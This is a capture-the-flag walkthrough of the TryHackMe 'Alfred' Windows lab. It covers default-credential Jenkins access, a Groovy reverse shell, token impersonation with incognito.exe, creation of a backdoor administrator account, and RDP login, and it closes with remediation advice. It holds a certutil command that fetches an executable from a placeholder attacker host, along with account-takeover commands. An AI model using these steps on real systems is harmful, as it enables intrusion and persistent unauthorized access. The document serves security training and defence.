# Alfred — TryHackMe Walkthrough

A walkthrough of the **Alfred** room on TryHackMe, covering Windows network reconnaissance, Jenkins enumeration, authenticated Groovy Script Console abuse, Windows reverse-shell access, and privilege escalation through the **SeImpersonatePrivilege** token-impersonation right.

The target exposes Microsoft IIS on port `80`, Jenkins on port `8080`, and an RDP service on port `3389`. The report accesses the Jenkins interface using the lab credentials `admin:admin`, then uses the Groovy Script Console to execute a reverse-shell payload. The callback provides an initial Windows shell in the context of `alfred\\bruce`. After retrieving the user flag, local enumeration identifies the enabled `SeImpersonatePrivilege`. The report transfers `incognito.exe` using `certutil`, enumerates available delegation tokens, and identifies `NT AUTHORITY\\SYSTEM`. It then creates a local account and adds it to the Administrators group, before using RDP to access the machine with administrative privileges.

> **Disclaimer:** This walkthrough is for the intentionally vulnerable TryHackMe lab only. Perform testing only against systems you own or have explicit permission to assess. Target addresses, credentials, callback addresses, and flags are lab-specific. The example credentials visible in the original report are not repeated here.

## Machine Information

| Property | Details |
|---|---|
| Platform | TryHackMe |
| Machine | Alfred |
| Difficulty | Easy |
| Operating System | Windows Server 2008 R2 (based on the shell banner) |
| Machine Type | Windows Boot2Root |
| Primary Services | HTTP (80), Jenkins/Jetty (8080), RDP (3389) |
| Web Server | Microsoft IIS 7.5 |
| Application | Jenkins (Jetty 9.4.z-SNAPSHOT) |
| Initial Vulnerability | Exposed Jenkins Script Console / Groovy command execution |
| Initial Access | Reverse shell through Jenkins Groovy |
| Initial User | `alfred\\bruce` |
| Privilege Escalation | Token impersonation (`SeImpersonatePrivilege`) |
| Tool | `incognito.exe` |
| Final Access | Local Administrators / SYSTEM-level access |

## Scope

The assessment covers the exposed HTTP services on ports `80` and `8080`, Jenkins authentication and Script Console functionality, reverse-shell execution, Windows user-context enumeration, privilege inspection, delegation-token enumeration, local account and group management, and RDP access using the account created during the lab.

## Objectives

- Enumerate TCP ports and identify web services and RDP.
- Identify the Jenkins interface running on port `8080`.
- Authenticate to the Jenkins interface using the lab credentials.
- Use the Jenkins Script Console to execute a Groovy reverse-shell payload.
- Establish a callback with Netcat and identify the initial Windows account.
- Locate and retrieve `user.txt` from the `bruce` desktop.
- Enumerate Windows privileges and identify `SeImpersonatePrivilege`.
- Transfer `incognito.exe` to the target using `certutil`.
- Enumerate delegation and impersonation tokens.
- Identify the available `NT AUTHORITY\\SYSTEM` token.
- Create a local account and add it to the local Administrators group.
- Verify the account and its group membership.
- Connect over RDP and verify administrative access.

## Skills & Tools

`Nmap` · `Jenkins` · `Groovy` · `Windows Enumeration` · `PowerShell/CMD` · `Netcat` · `Reverse Shell` · `whoami /priv` · `certutil` · `incognito.exe` · `Token Impersonation` · `SeImpersonatePrivilege` · `Windows User Management` · `RDP` · `xfreerdp`

## Attack Path

```text
Nmap reconnaissance
        |
        v
Identify IIS (80), Jenkins (8080), and RDP (3389)
        |
        v
Access Jenkins web interface
        |
        v
Authenticate with lab credentials
        |
        v
Open Jenkins Script Console
        |
        v
Execute Groovy reverse-shell payload
        |
        v
Initial shell as alfred\\bruce
        |
        v
Retrieve user.txt from Desktop
        |
        v
Enumerate Windows privileges
        |
        v
Identify SeImpersonatePrivilege
        |
        v
Transfer incognito.exe using certutil
        |
        v
Enumerate delegation tokens
        |
        v
Identify NT AUTHORITY\\SYSTEM
        |
        v
Create local account and add to Administrators
        |
        v
Connect over RDP
        |
        v
Administrative access and root.txt
```

## Walkthrough

### 1. Network Reconnaissance

Start with a service and version scan:

```bash
nmap -sC -sV <TARGET_IP>
```

The initial scan identifies Microsoft IIS on port `80` and a Jetty service on port `8080`. A follow-up scan in the report confirms RDP on port `3389`.

```bash
nmap -p- -T4 <TARGET_IP>
```

| Port | Service | Observation |
|---|---|---|
| 80 | HTTP | Microsoft IIS 7.5 |
| 8080 | HTTP | Jetty 9.4.z-SNAPSHOT; Jenkins interface |
| 3389 | MS-WBT-Server | Remote Desktop Protocol |

The Jenkins service on port `8080` is the primary initial attack surface. RDP becomes relevant after obtaining administrative access.

![Alfred walkthrough evidence 01](assets/alfred-stage-01.png)

The follow-up scan provides the additional port information, including `3389/tcp`:

![Alfred walkthrough evidence 02](assets/alfred-stage-02.png)

### 2. Jenkins Enumeration and Authentication

Browse to the Jenkins interface:

```text
http://<TARGET_IP>:8080/
```

The report identifies the Jenkins login page and successfully authenticates using the lab's default credentials. The original report records `admin:admin`; these credentials should be treated as lab-specific and must not be reused elsewhere.

After login, confirm that the Jenkins dashboard is accessible and locate the **Manage Jenkins** and **Script Console** functionality.

![Alfred walkthrough evidence 03](assets/alfred-stage-03.png)

### 3. Initial Access — Jenkins Groovy Script Console

Jenkins provides a Groovy Script Console that can execute code on the Jenkins host. Access to this feature is highly privileged and should be restricted to trusted administrators.

The report uses the Script Console to execute a Groovy reverse-shell payload. A Netcat listener is started on the attacking machine on port `5555`:

```bash
nc -nvlp 5555
```

Configure the Groovy payload with the attacker's reachable lab VPN address and listener port, then execute it from the Script Console. The screenshot shows the Groovy script entered in Jenkins and the listener receiving a connection.

![Alfred walkthrough evidence 04](assets/alfred-stage-04.png)

### 4. Confirm the Initial Windows Shell

When the payload runs, the listener receives a Windows command shell. Verify the current identity:

```cmd
whoami
```

The report confirms the context:

```text
alfred\bruce
```

This is the initial foothold on the Windows host. The shell is sufficient for basic enumeration and retrieving the user flag, but further privilege inspection is required for administrative access.

![Alfred walkthrough evidence 05](assets/alfred-stage-05.png)

### 5. Retrieve the User Flag

The report locates `user.txt` on the `bruce` user's Desktop:

```cmd
cd C:\Users\bruce\Desktop
dir
type user.txt
```

The screenshot shows the file listing and the flag output. The flag value is intentionally omitted from this public README.

![Alfred walkthrough evidence 06](assets/alfred-stage-06.png)

### 6. Windows Privilege Enumeration

Enumerate the privileges assigned to the current process:

```cmd
whoami /priv
```

The report identifies **SeImpersonatePrivilege** as enabled. This privilege can allow a process to impersonate a client token after authentication. In vulnerable or permissively configured Windows environments, it can provide a path to elevated access when combined with an appropriate token-impersonation technique.

![Alfred walkthrough evidence 07](assets/alfred-stage-07.png)

### 7. Transfer `incognito.exe` to the Target

The report uses `certutil` to download `incognito.exe` from the attacking machine. Start a temporary HTTP server from the directory containing the executable:

```bash
python3 -m http.server 80
```

From the Windows shell, retrieve the file:

```cmd
certutil.exe -urlcache -split -f http://<ATTACKER_IP>/incognito.exe incognito.exe
```

Confirm that the file is present:

```cmd
dir
```

Use a trusted copy of the tool and verify its integrity before running it. The original screenshot shows the download completing successfully and `incognito.exe` appearing on the Desktop.

![Alfred walkthrough evidence 08](assets/alfred-stage-08.png)

### 8. Enumerate Available Tokens

Run the token enumeration function:

```cmd
incognito.exe list_tokens -u
```

The report shows the available delegation tokens, including:

```text
NT AUTHORITY\SYSTEM
```

This indicates that a SYSTEM delegation token is available to the tool. The finding is the basis for the subsequent privilege-escalation stage.

![Alfred walkthrough evidence 09](assets/alfred-stage-09.png)

### 9. Create a Local Account

The report uses the token-impersonation tool to create a new local account. The original lab walkthrough uses the account name `admin1`; its example password is intentionally not reproduced here.

The corresponding command pattern is:

```cmd
incognito.exe add_user <USERNAME> <PASSWORD>
```

The screenshot confirms that the tool reports a successful account-creation operation.

![Alfred walkthrough evidence 10](assets/alfred-stage-10.png)

### 10. Add the Account to the Local Administrators Group

Add the newly created account to the local Administrators group:

```cmd
incognito.exe add_localgroup_user Administrators <USERNAME>
```

Verify the account and group membership:

```cmd
net user <USERNAME>
```

The report shows the account listed as a member of `Administrators`. This establishes the account's local administrative privileges.

![Alfred walkthrough evidence 11](assets/alfred-stage-11.png)

### 11. Connect over RDP

With the account added to the Administrators group, connect to the target over RDP. The report uses `xfreerdp` from the attacking machine:

```bash
xfreerdp /v:<TARGET_IP> /u:<USERNAME> /p:'<PASSWORD>'
```

Use the credentials created in the previous steps. The final screenshot shows the Windows desktop after successful RDP authentication.

![Alfred walkthrough evidence 12](assets/alfred-stage-12.png)

### 12. Verify Administrative Access and Retrieve the Root Flag

Once connected, verify the account's administrative context and locate the root flag as described in the lab. The report references `root.txt` under the Windows system configuration directory.

The final desktop screenshot is the evidence of successful RDP access. Avoid copying the lab flag or passwords into the public repository.

## Key Technical Findings

| Finding | Severity | Impact |
|---|---|---|
| Jenkins administrative interface exposed on port 8080 | High | Exposes a privileged application management surface |
| Jenkins Script Console accessible to the compromised account | Critical | Enables server-side Groovy execution and command execution on the host |
| Weak/default Jenkins credentials | High | Allows unauthorized access to administrative Jenkins functionality |
| `SeImpersonatePrivilege` enabled for the initial user context | High | May enable token impersonation and privilege escalation when a suitable token is available |
| SYSTEM delegation token available during enumeration | Critical | Provides a route to elevated token use in the lab environment |
| New account added to local Administrators group | Critical | Grants persistent local administrative access |

## Remediation Recommendations

- Restrict Jenkins to trusted administrative networks and place it behind appropriate access controls.
- Change default credentials immediately and enforce strong, unique authentication.
- Enable multi-factor authentication where supported and review Jenkins authentication and authorization settings.
- Restrict Script Console access to a small, trusted administrator group; do not expose it to ordinary project users.
- Keep Jenkins and installed plugins updated and remove unused plugins.
- Run Jenkins under a dedicated service account with the minimum privileges required.
- Review Windows service-account rights and remove `SeImpersonatePrivilege` where it is not required.
- Apply the principle of least privilege to local users and service accounts.
- Monitor token impersonation activity, suspicious process creation, and local Administrators group changes.
- Restrict RDP access to trusted management networks and require strong authentication.
- Remove unauthorized local accounts and rotate credentials following a suspected compromise.
- Audit the host for other exposed management interfaces and unnecessary services.

## References

- [TryHackMe — Alfred](https://tryhackme.com/room/alfred)
- [Jenkins Script Console Documentation](https://www.jenkins.io/doc/book/managing/script-console/)
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Microsoft — Windows Access Tokens](https://learn.microsoft.com/en-us/windows/win32/secauthz/access-tokens)
- [Microsoft — Privilege Constants](https://learn.microsoft.com/en-us/windows/win32/secauthz/privilege-constants)
- [Microsoft — certutil](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/certutil)
- [FreeRDP](https://github.com/FreeRDP/FreeRDP)

---

*All 12 screenshots are embedded directly in this README using standard Markdown image syntax. Images are stored in `assets/` and follow the original DOCX order: initial Nmap scan, follow-up port scan, Jenkins dashboard, Groovy Script Console and listener setup, initial reverse shell identity, user flag on the Desktop, enabled Windows privileges, `incognito.exe` transfer, token enumeration, local account creation, Administrators group membership verification, and final RDP desktop. Commands are copyable; target and callback addresses use placeholders, and passwords and flags are omitted.*
